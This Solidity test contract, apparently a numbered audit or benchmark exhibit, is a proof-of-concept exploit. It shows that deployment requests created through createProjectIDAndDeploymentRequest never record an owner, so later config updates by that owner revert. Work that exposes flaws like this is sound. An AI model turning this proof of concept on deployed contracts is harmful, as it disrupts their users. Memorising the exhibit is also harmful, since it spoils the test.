// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_293_L07b1_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 0);

        address user = address(0xB0B);
        _attacker(user);

        // Baseline: a request created via createAgentWithToken records deploymentOwners,
        // so the owner can update its config.
        bytes32 pid1 = keccak256("baseline-project");
        vm.prank(user);
        bytes32 req1 = blueprint.createAgentWithToken(
            pid1, "prop1", address(0), "url1", address(mockToken)
        );
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid1, req1);

        bytes memory data1 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), pid1, req1, "cfg1"
        );
        vm.prank(user);
        (bool okBefore, ) = _probe("updateConfig", address(blueprint), data1);
        assertTrue(okBefore, "baseline update should succeed");

        // Attacker (user) creates a direct deployment request: state-changing call
        // that never records deploymentOwners[requestID].
        bytes32 pid2 = keccak256("direct-project");
        vm.prank(user);
        bytes32 req2 = blueprint.createProjectIDAndDeploymentRequest(pid2, "prop2", "url2");
        vm.prank(workerAddress);
        blueprint.submitDeploymentRequest(pid2, req2);

        // Fresh legitimate update on the direct request now reverts.
        bytes memory data2 = abi.encodeWithSelector(
            blueprint.updateWorkerDeploymentConfig.selector,
            address(mockToken), pid2, req2, "cfg2"
        );
        vm.prank(user);
        (bool okAfter, ) = _probe("updateConfig", address(blueprint), data2);
        assertFalse(okAfter, "direct request update should revert");
    }
}
